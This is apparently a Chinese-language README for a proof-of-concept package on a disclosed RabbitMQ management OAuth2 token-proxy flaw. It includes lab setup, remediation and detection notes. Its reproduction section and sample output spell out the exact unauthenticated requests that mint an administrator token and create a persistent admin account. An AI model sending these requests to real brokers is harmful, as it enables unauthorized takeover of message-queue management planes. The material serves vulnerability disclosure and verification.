# RabbitMQ Management OAuth2 Token 代理未授权令牌铸造 —— 交付包说明

> **[English](README_EN.md)** ｜ 简体中文

GHSA-cfvg-5q96-8mhm（CVE 未分配）· 公开 2026-11-27 · Critical（CVSS 3.1 9.8，CWE-306）
漏洞原理详见 `VULN_ANALYSIS.md`（英文等价版 `VULN_ANALYSIS_EN.md`）。本 README 说明交付包内容与复现方法。

## 包内容

| 文件 | 说明 |
|---|---|
| `poc.py` | PoC，python3 标准库单文件、零第三方依赖：四步链（匿名铸 token → whoami administrator → 建号 → 登录）。机器判据 `STEP 1..4 PASS/FAIL` + 末行 `POC_PASS`/`POC_FAIL:<step>`，退出码 0/1。输出全英文原理级展示，主机名一律不回显 |
| `attack.pcap` | 容器侧抓取的完整攻击链抓包（40 包，8448 字节），见"pcap 说明" |
| `r6-response-excerpts.md` | 修复前后五行对照的逐字节原始响应（4.4.0 vs 4.4.1） |
| `VULN_ANALYSIS.md` / `VULN_ANALYSIS_EN.md` | 漏洞原理分析（中文为准，英文等价） |
| `README.md` / `README_EN.md` | 本说明（中英等价） |

## 影响版本

- 受影响：**4.4.0、4.3.3–4.3.7、4.2.9–4.2.12**。前提是部署满足"受影响配置"形状（management 插件 OAuth2 SSO 配置了 `oauth_client_secret`，见前置条件）；管理插件默认不配 OAuth2 时不中招。
- 修复：**4.4.1 / 4.3.8 / 4.2.13**（PR #17937，token 代理转发前增加 `check_grant_type` 白名单，仅放行 `authorization_code` / `refresh_token`）。

## 快速复现

```
python3 poc.py -t http://<TARGET>:18181
```

- `-t/--target` 必填：RabbitMQ 管理端口基础 URL，例 `http://<TARGET>:18181`。
- `--rs-id` / `--client-id` **默认自动发现**：脚本先匿名 `GET /js/oidc-oauth/bootstrap.js`，解出 resource server id 与 `oauth_client_id`（即 broker 持有 secret 的那个 client）直接使用；显式传参可覆盖自动发现；发现失败回退文档默认值 `rabbitmq` / `my_spa_client`。
- 其他可覆盖：`--marker-user pcaprun`、`--marker-pass <pw>`（默认随机）、`--timeout 15`、`-q/--quiet`（只留精简机器流）。机器判据两种模式一致。

示例输出（默认模式，节选；与 poc.py 源码逐行对应）：

```
==========================================================================
GHSA-cfvg-5q96-8mhm PoC — unauthenticated admin-token mint via the
management OAuth2 token proxy
target : <TARGET> (host hidden; set with -t)
rs-id  : rabbitmq   client-id: my_spa_client
==========================================================================
[*] rs-id/client-id auto-discovered via unauthenticated GET /js/oidc-oauth/bootstrap.js

[STEP 1] POST /js/oidc-oauth/token-endpoint/rabbitmq   (no credentials at all)
         body: grant_type=client_credentials&client_id=my_spa_client
<< 200
   admin JWT minted through the broker's own client identity:
   alg=RS256  aud=rabbitmq  azp=my_spa_client
   scope=rabbitmq.tag:administrator  jti=<per-mint uuid>  ttl=3600s
STEP 1 PASS: mint http=200 jwt3seg=True ...

[STEP 2] GET /api/whoami   (Bearer <step-1 JWT>)
<< 200 tags=['administrator']   -> the token is administrator on the management API
STEP 2 PASS: whoami http=200 tags=['administrator'] ...

[STEP 3] PUT /api/users/<marker-user>   (body: {"password":"<random>","tags":["administrator"]})
<< 201 (created)   -> management-plane takeover persisted
STEP 3 PASS: PUT /api/users/<marker-user> http=201 ...

[STEP 4] GET /api/whoami   (Basic <marker-user>:<pw>)
<< 200 tags=['administrator']   -> standalone admin login works
STEP 4 PASS: login <marker-user> http=200 tags=['administrator'] ...

[summary] unauthenticated POST -> broker injects its own oauth_client_secret
          and relays to the IdP -> admin-scope JWT
          root cause: token proxy has no is_authorized/3 and no grant-type
          filter; fixed in 4.4.1 (PR #17937)
POC_PASS
```

预期：4 步全 PASS、末行 `POC_PASS`、退出码 0。对照修复版（`rabbitmq:4.4.1-management`）：STEP 1 变 `POC_FAIL:mint`（同请求固定回 `400 {"error":"unsupported_grant_type"}`，代理层自拒、无 error_description）。

### UI 浏览器登录验证（操作者自复现）

1. `python3 poc.py -t http://<TARGET>:18181 --marker-user <你起的名> --marker-pass <你的密码>`（PoC 建号并登录验证）；
2. 浏览器打开 `http://<TARGET>:18181`；
3. oauth 启用时管理 UI 默认隐藏账密表单（bootstrap.js 渲染 `"oauth_disable_basic_auth":true`）——要开浏览器账密登录，需在 broker 显式配置 `management.oauth_disable_basic_auth = false` 并重启。表单是 **"Basic Authentication" 折叠面板，需点开展开**；
4. 用第 1 步自选的账密登录 → 应看到 administrator 面板。

前提注记：本靶场已配 `management.oauth_disable_basic_auth = false`，并已用自选账号浏览器实测（登录成功、进入 administrator 面板）。未配该键的部署只能走 API 验证：`curl -u <user>:<pw> http://<TARGET>:18181/api/whoami`。
已知无害现象：从容器网外用浏览器访问时点 SSO 按钮会报 "OAuth resource not available. OpenId Discovery endpoint https://g1a-keycloak:8443/... not reachable"——issuer 主机名仅容器网内可解析，账密登录不受影响。

## 前置条件（受影响配置形状，缺一不中）

1. `rabbitmq_management` + `rabbitmq_auth_backend_oauth2` 插件启用；
2. management 侧配置 `oauth_provider_url` / `oauth_client_id` / **`oauth_client_secret`**——洞的关键是 broker 存了 secret 并替请求注入；没有 secret 时代理直接拒服务（`no_client_secret` → 404），打不动；
3. IdP（Keycloak 等）对 broker 可达，client 允许 client_credentials（Keycloak：serviceAccountsEnabled=true），且其 defaultClientScopes 含高权限 tag 映射（如 `rabbitmq.tag:administrator`）；
4. 管理端口对攻击者可达。

参数从哪来（真实环境侦察）：脚本**默认自动做这一步**——匿名 `GET /js/oidc-oauth/bootstrap.js`，`set_oauth_settings({...})` 明文给出 resource server id、`oauth_client_id`、`oauth_provider_url`、`oauth_scopes`、`use_token_endpoint_proxy`，脚本解出前两者直接用于攻击（成功时输出 `[*] ... auto-discovered` 一行）。想人工核对就自己拉一遍 bootstrap.js；显式 `--rs-id` / `--client-id` 可覆盖自动发现。注意 `GET /api/auth` 在 4.4.0 是 not_found，不能作侦察通道。

## 靶场环境说明

本仓全部实测在一台独立 Docker 靶场服务器上完成（容器与端口如下，环境按操作者指令**保留现役、未销毁**）：

> 注：主复现完成后，应操作者要求对部署值做了一次**轮换**（resource server id → `corp-rs-01`，OAuth2 client → `sso-web-777`，secret 更换，旧值 `rabbitmq`/`my_spa_client` 已失效）；现役部署即轮换后形状，poc 的 bootstrap.js 自动发现正是在这次"盲值"部署上验证通过的——不带任何参数、只给 `-t`，全链 `POC_PASS`。

| 容器 | 镜像 | 端口映射 | 角色 |
|---|---|---|---|
| g1a-rabbitmq | `rabbitmq:4.4.0-management` | 18181→15672（mgmt）、18182→5672（amqp） | 漏洞版靶标 |
| g1a-keycloak | `quay.io/keycloak/keycloak:26.0` | 18183→8443（TLS，`start-dev --import-realm`） | IdP |
| g2a-rmq441 | `rabbitmq:4.4.1-management` | 18184→15672 | 修复版对照（同 conf/同 CA/同 IdP，仅换镜像 tag） |

- Keycloak realm 内唯一 OAuth2 client（初建为 `my_spa_client`，部署值轮换后为 `sso-web-777`，见上方注记）：confidential + serviceAccountsEnabled=true，aud 自定义 mapper→rabbitmq，defaultClientScopes 含 `rabbitmq.tag:administrator`（protocolMappers=null，Keycloak 自动把已授予 scope 写进 JWT scope claim）。
- broker 配置模板：`lanes/G1-A/rabbitmq.conf`——`auth_backends.1=rabbit_auth_backend_oauth2`（issuer 用容器网内 https 形状写死）、management 侧 `oauth_enabled`/`oauth_client_id`/`oauth_client_secret`/`oauth_resource_servers.1.*` 四键、`auth_backends.2=internal`（建号后的密码登录靠这一位落穿）。
- TLS：openssl 自签 CA 签 Keycloak 证书（SAN 含容器名），CA 挂载进 broker 信任。

复刻要点（从零重建）：

1. `docker network create`；openssl 自签 CA + Keycloak 服务器证书（权限 644，600 会导致容器内非 root 读不了而启动失败）；
2. 落 rabbitmq.conf + `enabled_plugins`（`[rabbitmq_management,rabbitmq_auth_backend_oauth2].`）+ realm 导入 JSON；
3. `docker run` 起 Keycloak（挂 import/tls）与 rabbitmq（挂 conf/plugins/CA，均 ro）；
4. Keycloak 就绪约 50–60s；rabbitmq 管理口未认证返回 401 即就绪。

逐条 docker run 命令见 `working-memory/handoff-G1-A.md`（复刻方法节）与 `handoff-G2-A.md`（4.4.1 对照容器）。

### 复现坑（照抄配置最容易踩的）

- **management 侧 resource server 键没有 `oauth_provider_id`**：4.4.0 管理 OAuth2 只认 `oauth_resource_servers.1.oauth_provider_url`；`oauth_provider_id` 是非法键，启动即拒——management 与 auth_oauth2 两节键名形状不同，不能互相照抄。
- **issuer 强制 https**：oauth2 认证后端拒 http issuer；Keycloak 未固定 hostname 时 issuer 按请求 Host 动态生成，discovery 校验必须从 broker 容器网内发起。
- **官方教程原配不配 `management.oauth_client_secret`** → 代理 `no_client_secret` 拒服务（404）。那不是"漏洞打不动"的假阴性，是配置不在受影响形状内。
- 容器内 tcpdump 抓 `port 15672` 时不要加 `-U`：实测该组合退出时丢全部已缓冲包（内核命中 40、落盘 0），去掉 `-U` 正常。

## pcap 说明

- `attack.pcap`（40 包，8448 字节，magic d4c3b2a1）：在 broker 容器内抓取的一次完整攻击链（铸 token → whoami → 建号 → 登录，filter `port 15672`），含 `POST /js/oidc-oauth/token-endpoint/rabbitmq`、`grant_type=client_credentials`、`GET /api/whoami` 等明文 HTTP。
- **只含攻击者↔管理口这一条腿**：broker↔IdP 腿是 TLS（8443），既不在 filter 内也不可读。
- pcap 中的 JWT 是自建靶场自签 CA 下发的 token，无真实凭据；未做脱敏副本。
- 判别锚点（系统自发行为不含、攻击必含）：对 `/js/oidc-oauth/token-endpoint/*` 的无 Authorization 头 POST，form 含 `grant_type=client_credentials`；修复版对同请求固定回 `400 unsupported_grant_type`（无 error_description），可与 IdP 转发错误体区分。

## 五行归因结果

逐字节原始响应见 `r6-response-excerpts.md`；机器判定 `lanes/G2-A/evidence/r6-verdict.txt | VERDICT=R6_PASS`。

| # | 请求 | 版本 | 结果 | 含义 |
|---|---|---|---|---|
| 1 | `grant_type=client_credentials&client_id=my_spa_client` | 4.4.0 | `200` + 三段 JWT，scope=`rabbitmq.tag:administrator` | 漏洞成立 |
| 2 | `grant_type=garbage&client_id=my_spa_client` | 4.4.0 | `400 {"error":"unsupported_grant_type","error_description":"Unsupported grant_type"}` | IdP 错误体经代理原样转发（拒的是 IdP 不是代理） |
| 3 | 空 body / 只 grant_type 无 client_id | 4.4.0 | `400 invalid_request`；`401 invalid_client` | 缺参/客户端不配对被拒 |
| 4 | `grant_type=authorization_code` + 伪 code | 4.4.0 | `400 {"error":"invalid_grant","error_description":"Code not valid"}` | 正常 authorization_code 转发功能存活 |
| 5 | 同攻击载荷 | 4.4.1 | `400 {"error":"unsupported_grant_type"}`（无 error_description） | **修复判据核心：代理层自拒**；限 grant 而非拆端点 |
| 附 | 行 4 同载荷 | 4.4.1 | `400 invalid_grant`（带 error_description） | 修复版白名单保留 authorization_code 转发，修复精准 |

可重复性：漏洞版连铸 3/3（jti 互异，`lanes/G2-A/evidence/r4-3of3.out | CP1_PASS`）；现役环境 PoC 完整重放 2/2（两次 `POC_PASS`、jti 互异）。

## 修复建议

1. 升级到 4.4.1 / 4.3.8 / 4.2.13（token 代理只放行 `authorization_code` / `refresh_token`，其余 grant 直接 `400 unsupported_grant_type`；`authorization_code` 转发不受影响）。
2. 无法升级时缓解：删除 `management.oauth_client_secret`（代理退化为拒服务；注意会同时停用依赖代理的 UI SSO 登录流），或把管理端口放到前置认证/网络隔离之后。
3. 轮换该 confidential client 的 secret 并评估已铸 token——补丁不撤销补丁前已铸出的 JWT。

## 诚实边界

- **AMQP 面未测**：advisory 声称铸出的 token 放在 SASL PLAIN password 位可被 AMQP 0-9-1 监听器接受（`rabbit_auth_backend_oauth2.erl:433-442`），本仓只实测了管理面（18181），未在 18182 复测，该面结论目前是 advisory 转述而非本仓实测。
- **R7 改形**：全新环境重建重放项经操作者指令豁免（要求保留现役环境不销毁），改为现役环境完整重放：PoC 连跑 2/2 全链 PASS（两次 `POC_PASS`，jti 互异，marker 用户 `pcaprun`）。
- **scope 参数 relay 放大未单独实测**（H2 只到 relay 语义验证就停）：本靶场 admin scope 已由 defaultClientScopes 自动携带，攻击请求不需要带 scope。
- poc.py 的 step2/step4 记录行在"HTTP 200 但响应非 JSON"时会以异常退出而非 `POC_FAIL`（判据 PASS 路径不受影响）。
- pcap 中 JWT 为明文（自建靶场 token，无真实凭据），未做脱敏副本。

## 参考

- Advisory：GHSA-cfvg-5q96-8mhm <https://github.com/rabbitmq/rabbitmq/security/advisories/GHSA-cfvg-5q96-8mhm>
- 修复 PR：rabbitmq/rabbitmq#17937
- 官方 OAuth2 教程：<https://github.com/rabbitmq/rabbitmq-oauth2-tutorial>
- 本仓证据索引：账本 `working-memory/rmq-oauth2-token-proxy.md`、交接卡 `working-memory/handoff-G1-A.md` / `handoff-G2-A.md`
